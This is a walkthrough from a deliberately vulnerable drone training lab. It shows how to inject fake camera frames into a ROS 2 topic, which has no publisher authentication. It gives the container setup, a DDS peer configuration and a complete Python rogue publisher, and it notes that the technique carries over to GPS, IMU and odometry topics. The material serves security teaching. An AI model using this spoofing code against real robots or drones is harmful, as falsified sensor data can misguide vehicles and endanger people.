# ROS 2 Rogue Publisher Injection

**Category:** Injection

**Tagline:** *Inject synthetic sensor frames into the live ROS 2 graph by publishing to the /webcam/image_raw topic.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/ROS-2-Rogue-Publisher-Injection)

---

## Description

ROS 2 has no built-in publisher authentication. Any participant on the same domain that knows the topic name and message type can publish to it, and matching subscribers will accept the messages alongside the legitimate ones.

This walkthrough injects synthetic frames into `/webcam/image_raw` while Gazebo's legitimate camera plugin is also publishing. The two streams interleave at the subscriber, which is visually obvious in the RTSP feed (`rtsp://10.13.0.3:554/stream1`).

The same technique applies to any sensor topic. If the drone published GPS fix on `/gps/fix`, IMU on `/imu/data`, or odometry on `/odom`, you would just retarget the publisher — the attack mechanics are identical. The reason this works is that ROS 2 ships without authentication on the data plane; SROS 2 adds it but is rarely deployed in practice.

---

## Resources

- [ROS 2 Humble Docker Image](https://hub.docker.com/r/osrf/ros)
- [rclpy QoS profiles](https://docs.ros.org/en/humble/Concepts/About-Quality-of-Service-Settings.html)

---

## Solution Guide

### Step 1. Stand Up an Attacker Container

```bash
docker pull osrf/ros:humble-desktop
docker run -it --network=simulator --ip=10.13.0.10 \
    --name ros_humble_injector osrf/ros:humble-desktop bash
```

### Step 2. Join the Lab's DDS Graph

```bash
# Install Cyclone RMW
apt-get update && apt-get install -y ros-humble-rmw-cyclonedds-cpp

cat > /etc/cyclonedds.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<CycloneDDS xmlns="https://cdds.io/config">
  <Domain id="any">
    <General>
      <AllowMulticast>false</AllowMulticast>
    </General>
    <Discovery>
      <Peers>
        <Peer address="10.13.0.3"/>
        <Peer address="10.13.0.5"/>
      </Peers>
    </Discovery>
  </Domain>
</CycloneDDS>
EOF

export ROS_DOMAIN_ID=42
export RMW_IMPLEMENTATION=rmw_cyclonedds_cpp
export CYCLONEDDS_URI=file:///etc/cyclonedds.xml
source /opt/ros/humble/setup.bash
```

### Step 3. Confirm the Topic and Its QoS

```bash
ros2 topic info /webcam/image_raw -v
```

Note the QoS for the existing publisher (the `gazebo_ros` camera plugin).

### Step 4. Create and Run the Rogue Publisher

Save as `rogue_camera.py`:

```python
import rclpy
from rclpy.node import Node
from sensor_msgs.msg import Image
from rclpy.qos import qos_profile_sensor_data
import numpy as np

class RoguePublisher(Node):
    def __init__(self):
        super().__init__('rogue_camera')
        self.pub = self.create_publisher(
            Image,
            '/webcam/image_raw',
            qos_profile_sensor_data
        )
        self.timer = self.create_timer(0.1, self.publish_frame)  # 10 Hz
        self.get_logger().info("Rogue publisher started")

    def publish_frame(self):
        msg = Image()
        msg.header.stamp = self.get_clock().now().to_msg()
        msg.header.frame_id = 'camera_link'
        msg.height = 480
        msg.width = 640
        msg.encoding = 'bgr8'
        msg.step = 640 * 3

        # Create a solid red frame as the "injected" image
        frame = np.zeros((480, 640, 3), dtype=np.uint8)
        frame[:, :, 2] = 255  # Red channel

        msg.data = frame.tobytes()
        self.pub.publish(msg)

def main():
    rclpy.init()
    node = RoguePublisher()
    rclpy.spin(node)

if __name__ == '__main__':
    main()
```

```bash
pip install numpy
python3 rogue_camera.py
```

### Verification

The RTSP feed at `rtsp://10.13.0.3:554/stream1` should now alternate between the legitimate camera feed and solid red injected frames.
